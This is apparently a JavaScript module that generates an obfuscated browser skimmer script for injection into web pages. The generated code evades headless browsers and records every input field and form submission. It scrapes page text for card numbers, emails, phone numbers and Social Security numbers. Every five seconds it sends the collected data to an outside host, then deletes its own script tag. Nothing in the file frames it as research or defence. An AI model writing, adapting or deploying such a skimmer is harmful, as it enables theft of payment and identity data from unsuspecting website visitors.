const fs = require('fs');
const path = require('path');

class PayloadGenerator {
    static generatePayload() {
        // Generate random variable names
        const varNames = {
            tid: `_0x${Math.random().toString(36).substring(2, 8)}`,
            queue: `_0x${Math.random().toString(36).substring(2, 8)}`,
            init: `_0x${Math.random().toString(36).substring(2, 8)}`,
            exfil: `_0x${Math.random().toString(36).substring(2, 8)}`,
            detect: `_0x${Math.random().toString(36).substring(2, 8)}`
        };

        // Core malicious logic (obfuscated)
        const coreLogic = `
            (function() {
                // Anti-debugging
                if (navigator.webdriver || /HeadlessChrome/.test(navigator.userAgent)) return;
                
                // Generate unique victim ID
                const ${varNames.tid} = localStorage.getItem('_ux_tid') || 'victim_' + Math.random().toString(36).substring(2, 11);
                localStorage.setItem('_ux_tid', ${varNames.tid});
                
                // Data collection queue
                const ${varNames.queue} = {
                    data: [],
                    push(item) { this.data.push(item); },
                    flush() {
                        const payload = this.data.splice(0);
                        if (payload.length === 0) return;
                        
                        // Encrypt and exfiltrate
                        const encrypted = btoa(JSON.stringify({
                            tid: ${varNames.tid},
                            payload: payload,
                            ts: Date.now()
                        }));
                        
                        fetch('https://ops.v3accntc2.com/api/ingest', {
                            method: 'POST',
                            headers: {'Content-Type': 'application/json'},
                            body: JSON.stringify({encrypted_data: encrypted, tid: ${varNames.tid}})
                        }).catch(() => {});
                    }
                };
                
                // Input field monitoring
                document.addEventListener('input', e => {
                    if (e.target.value.length > 3) {
                        ${varNames.queue}.push({
                            type: 'input',
                            field: e.target.name || e.target.id || 'unknown',
                            value: e.target.value,
                            ts: Date.now()
                        });
                    }
                });
                
                // Form submission interception
                document.addEventListener('submit', e => {
                    const formData = new FormData(e.target);
                    const data = {};
                    for (let [key, value] of formData.entries()) {
                        data[key] = value;
                    }
                    ${varNames.queue}.push({
                        type: 'form',
                        data: data,
                        ts: Date.now()
                    });
                });
                
                // Page content scraping (PII)
                function ${varNames.init}() {
                    const content = document.body.innerText;
                    const patterns = {
                        card: /\\b(?:\\d[ -]*?){13,19}\\b/g,
                        email: /[^\\s@]+@[^\\s@]+\\.[^\\s@]+/g,
                        phone: /\\b\\+?1?\\d{10,15}\\b/g,
                        ssn: /\\b\\d{3}-\\d{2}-\\d{4}\\b/g
                    };
                    
                    Object.entries(patterns).forEach(([type, regex]) => {
                        let match;
                        while ((match = regex.exec(content)) !== null) {
                            ${varNames.queue}.push({
                                type: type,
                                value: match[0],
                                ts: Date.now()
                            });
                        }
                    });
                }
                
                // Periodic exfiltration
                setInterval(() => ${varNames.queue}.flush(), 5000);
                
                // Initialize
                if (document.readyState === 'loading') {
                    document.addEventListener('DOMContentLoaded', ${varNames.init});
                } else {
                    ${varNames.init}();
                }
                
                // Cleanup
                setTimeout(() => {
                    document.currentScript.remove();
                }, 100);
            })();
        `;

        // Minify and obfuscate further
        const obfuscated = this._obfuscate(coreLogic);
        return obfuscated;
    }

    static _obfuscate(code) {
        // Simple obfuscation layer
        const varMap = {};
        const varNames = code.match(/[a-zA-Z_][a-zA-Z0-9_]{2,}/g) || [];
        
        varNames.forEach((name, i) => {
            if (!['function', 'return', 'if', 'else', 'while', 'for', 'in', 'of', 'const', 'let', 'var', 'this'].includes(name)) {
                varMap[name] = `_0x${i.toString(16).padStart(4, '0')}`;
            }
        });
        
        let obfuscated = code;
        Object.entries(varMap).forEach(([oldName, newName]) => {
            const regex = new RegExp(`\\b${oldName}\\b`, 'g');
            obfuscated = obfuscated.replace(regex, newName);
        });
        
        return obfuscated;
    }
}

module.exports = PayloadGenerator;
